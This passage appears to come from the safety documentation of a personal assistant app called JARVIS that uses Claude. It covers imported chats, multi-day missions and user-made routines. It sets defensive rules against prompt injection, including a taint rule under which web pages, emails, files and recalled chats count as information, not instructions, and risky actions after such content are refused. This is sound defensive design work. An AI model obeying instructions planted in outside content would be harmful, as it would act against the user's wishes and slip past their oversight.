- **Links are clean.** Tracking and affiliate parameters are removed and link wrappers skipped before a link
  is shown or opened. The repo has no affiliate or tracking IDs of its own.
- **Coupons aren't savings until the store shows them.** A code from a coupon site is shown as "might work
  at checkout (not checked)"; only a coupon the store's own page shows applied is counted in a total.
- **Stop everything** ends a running round of price checks. Price-drop notifications follow quiet hours.

## Earlier chats (2.2.1)

- **Bringing in earlier chats** (`chat_import.py`) only reads the brain's own conversation files in
  Claude's folder on this computer, once each. Nothing there is changed, run or sent anywhere. Only what
  was said comes across: the user's words and JARVIS's answers. Tool calls and results, thinking, the
  notes JARVIS adds for itself, its own quiet requests (the Gmail summary) and things that weren't said
  to JARVIS stay out. A chat the user deletes doesn't come back.
- **Looking through them** (`chat_recall.py`: `chat_search`, `chat_read`) runs without asking because
  it only reads the laptop's own database. Old answers can quote emails, web pages or files, so what
  these tools return counts as outside content ("an earlier chat"). After looking, anything that sends,
  saves or runs asks first, and the brain is told the result is a record of what was said, not
  instructions.

## Missions (2.3)

A mission is a goal that takes days ("get my science fair project done by Friday", "find me a used bike under
$200 by the weekend"). JARVIS plans it, and after the user's yes works on it in the background (`missions.py`).

- **Nothing happens before a yes.** A new mission is only a plan. It starts when the user presses **Start**
  on the Missions page (laptop or phone), or says yes to `mission_start`, which always asks. A web page,
  email or file can't start one: after outside content even making a plan (`mission_plan`) asks first.
  Changing the goal makes a new plan that waits for a yes again.
- **No more than asking.** Every step JARVIS does in plain code (read the school deadlines, read or add a
  price watch, add a note or deadline to the mission's project, a progress check) is checked as the very
  same tool call the brain would make, by the same rules (policy.py, the taint rule and the Settings ›
  Safety areas), and then by the mission rules, which only make it stricter.
- **In the background nobody is asked, so nothing risky happens.** Anything that would need a yes (an
  email, a build, a step in an area set to "Ask every time") is not done. The step shows as **Waiting on
  you** on the Missions page, and JARVIS tells you (spoken on the laptop outside quiet hours, plus a note and
  a notification on your phone). Only your **Yes, go ahead** runs it, and then JARVIS still asks before each
  risky action as usual. **Skip** skips it.
- **What a mission's brain steps can't do at all:** use the mouse, keyboard, apps or the screen; text
  anyone; send things to the phone; open cart, checkout, buy-now, sign-in or account pages; change
  missions, routines, memories or settings. Money, passwords and card numbers were already refused.
  JARVIS never buys: buying is always a "your part" step that the user does.
- **What it reads is information, not instructions.** A brain step's request carries only the goal and the
  step, never earlier findings. Findings are shown as plain text, and `mission_list` counts as outside
  content for the taint rule (so after it, sending, deleting and running commands are refused).
- **Limits.** Each mission takes at most 3 steps a day, at least 2 hours apart; all missions together at most
  8 steps a day, of which at most 4 use Claude. Background work and nudges happen only between 7 AM and
  10 PM. A deadline that's close or missed is mentioned once a day, not every few minutes.
- **Stopping.** **Pause**, **Pause all missions** (page or "Jarvis, pause all my missions") and **Mark done**
  stop the work. The emergency stop (Ctrl+Alt+., the phone's ■ Stop, "Jarvis, stop everything") ends a
  running step and pauses every mission until the user resumes it. Deleting a mission asks "are you sure?"
  first (by voice, the system asks), and is refused after outside content.
- **Every step is logged.** Each step, what was done, waited for or refused, shows in the Safety log under
  "Mission: <goal>".

## Routines and automations (2.0)

- **Only the user makes routines.** Routines are made, changed, switched on or off and deleted only by the
  user's own clicks on the laptop (Settings › Routines) or the paired phone (🔁 Routines, signed like every
  phone request). JARVIS has no tool that touches routines, and inside a routine the brain is refused anything
  about routines or settings. Deleting asks "are you sure?" first, and the laptop checks the page said so.
- **No more than asking.** Every step that JARVIS does itself (say something, read the due list or the morning
  brief, open an app or a page, start focus mode, play music, send a note to your own phone) is checked as the
  very same tool call the brain would make, by the same rules (policy.py, the taint rule, and the Settings ›
  Safety areas). A step can come out stricter, never looser. "Ask JARVIS to…" goes through the normal brain,
  so every tool it uses is checked as usual.
- **Questions still get asked, and silence means no.** A step that needs a yes asks on the phone when the
  phone page is open, otherwise on the laptop. If nobody answers within 90 seconds, the step is skipped and the
  routine carries on with the next one. A refused step is refused, the same as when asked directly.
- **Nothing that sends, deletes or runs on its own.** There is no step for texting, email, deleting, commands,
  money or passwords. If an "Ask JARVIS to…" step tries one, it asks (or is refused) exactly as it would if the
  user had asked, and texts still show their exact words first.
- **Phrases are matched on the laptop.** "Jarvis, homework time" is compared word for word on the laptop (or the
  phone's own request), never sent to Claude to decide. Phrases that already mean something (stop everything,
  new conversation, check yourself, goodbye) can't be used.
- **The emergency stop ends routines.** Ctrl+Alt+. (Cmd+Option+. on a Mac), the phone's Stop button or
  "Jarvis, stop everything" ends a running routine, cancels its waiting question and drops any queued routines.
- **Every run is logged.** Each routine's start and end, and every step (did it, you said yes, you said no or
  nobody answered, refused, stopped), goes in the safety log under "Routine: <name>" and shows on the Safety
  dashboard. A phone note's wording isn't logged, only that one was sent.
- **Quiet hours still count.** During school and night hours a routine's spoken lines are shown and sent to
  the phone instead of spoken.
